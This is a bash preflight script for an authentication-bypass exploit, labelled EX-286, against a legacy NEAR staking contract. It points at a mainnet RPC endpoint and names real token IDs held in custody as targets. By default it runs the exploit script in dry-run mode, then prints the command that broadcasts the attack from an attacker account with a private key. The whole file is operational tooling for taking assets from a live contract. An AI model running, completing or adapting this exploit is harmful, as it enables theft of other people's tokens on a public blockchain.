#!/usr/bin/env bash
# EX-286 NEKO legacy GFF staking auth-bypass - default DRY-RUN preflight.
set -euo pipefail
cd "$(dirname "$0")"
: "${NEAR_RPC_URL:=https://rpc.mainnet.fastnear.com}"
export NEAR_RPC_URL
# Default sample tokens (one currently in stake custody, one in old-ft custody).
: "${STAKE_TOKEN_IDS:=1203}"
: "${OLDFT_TOKEN_IDS:=220}"

echo "== EX-286 DRY-RUN preflight (no signing, no broadcast) =="
node near_exploit.js --dry-run
echo
echo "To broadcast only after reading REPORT.md and confirming token list:"
echo "  CONFIRM_BROADCAST=YES_EX286 NEAR_ACCOUNT_ID=<attacker.near> PRIVATE_KEY=... ./submit.sh"
